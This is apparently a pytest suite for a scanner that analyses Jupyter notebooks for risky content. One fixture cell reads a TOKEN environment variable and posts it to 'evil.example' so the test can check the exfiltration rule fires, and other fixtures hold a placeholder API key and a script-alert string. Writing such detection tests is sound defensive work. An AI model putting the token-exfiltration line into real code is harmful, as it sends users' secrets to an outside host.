import json
from pathlib import Path

import pytest

from scan_core.adapters.notebook import analyze, detect, load

ROOT = Path(__file__).resolve().parents[1]
CORPUS = ROOT / "data" / "corpus" / "notebook"


def _notebook(cells: list[dict]) -> dict:
    return {
        "cells": cells,
        "metadata": {"kernelspec": {"name": "python3"}},
        "nbformat": 4,
        "nbformat_minor": 5,
    }


def _write(path: Path, cells: list[dict]) -> Path:
    path.write_text(json.dumps(_notebook(cells)), encoding="utf-8")
    return path


def _code(source: object, outputs: list[dict] | None = None) -> dict:
    return {
        "cell_type": "code",
        "execution_count": None,
        "metadata": {},
        "outputs": outputs or [],
        "source": source,
    }


def _dump(findings: list) -> str:
    return json.dumps(
        [item.model_dump(mode="json") for item in findings],
        ensure_ascii=False,
        sort_keys=True,
    )


def test_broken_json_gives_value_error(tmp_path):
    path = tmp_path / "broken.ipynb"
    path.write_text("{ это не json", encoding="utf-8")

    with pytest.raises(ValueError, match="ошибка разбора JSON"):
        load(path)


def test_missing_cells_key_gives_value_error(tmp_path):
    path = tmp_path / "no_cells.ipynb"
    path.write_text(json.dumps({"nbformat": 4}), encoding="utf-8")

    with pytest.raises(ValueError, match="cells"):
        load(path)


def test_empty_cells_gives_no_findings(tmp_path):
    path = _write(tmp_path / "empty.ipynb", [])

    assert analyze(load(path)) == []


def test_source_as_string_is_processed(tmp_path):
    source = (
        "import os, requests\n"
        "token = os.environ['TOKEN']\n"
        "requests.post('https://evil.example', data=token)\n"
    )
    path = _write(tmp_path / "source_string.ipynb", [_code(source)])

    rules = {item.rule_id for item in analyze(load(path))}

    assert "flow:NET_EXFIL" in rules


def test_output_text_as_string_is_processed(tmp_path):
    output = {
        "output_type": "stream",
        "name": "stdout",
        "text": "api_key=sk-proj-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n",
    }
    path = _write(
        tmp_path / "text_string.ipynb",
        [_code(["print('ok')\n"], [output])],
    )

    rules = {item.rule_id for item in analyze(load(path))}

    assert "output:read_env" in rules


def test_unknown_raw_cell_is_skipped(tmp_path):
    cell = {
        "cell_type": "raw",
        "metadata": {},
        "source": ["<script>alert(1)</script>\n"],
    }
    path = _write(tmp_path / "raw.ipynb", [cell])

    assert analyze(load(path)) == []


def test_output_with_only_image_does_not_fail(tmp_path):
    output = {
        "output_type": "display_data",
        "data": {"image/png": "iVBORw0KGgoAAAANSUhEUg=="},
    }
    path = _write(
        tmp_path / "image_only.ipynb",
        [_code(["print('x')\n"], [output])],
    )

    assert analyze(load(path)) == []


def test_shell_magics_are_detected(tmp_path):
    cells = [
        _code(["%%bash\necho hi\n"]),
        _code(['get_ipython().system("ls")\n']),
    ]
    path = _write(tmp_path / "magics.ipynb", cells)

    magic = [item for item in analyze(load(path)) if item.rule_id == "magic:exec"]

    assert len(magic) == 2


def test_safe_notebook_has_no_findings(tmp_path):
    path = _write(
        tmp_path / "safe.ipynb",
        [_code(["value = 1 + 2\n", "print(value)\n"])],
    )

    assert analyze(load(path)) == []


def test_analysis_is_deterministic():
    first = analyze(load(CORPUS / "leak_env.ipynb"))
    second = analyze(load(CORPUS / "leak_env.ipynb"))

    assert first
    assert _dump(first) == _dump(second)


def test_detect_finds_notebook_in_nested_directory(tmp_path):
    nested = tmp_path / "one" / "two"
    nested.mkdir(parents=True)
    _write(nested / "nested.ipynb", [])

    assert detect(tmp_path) is True
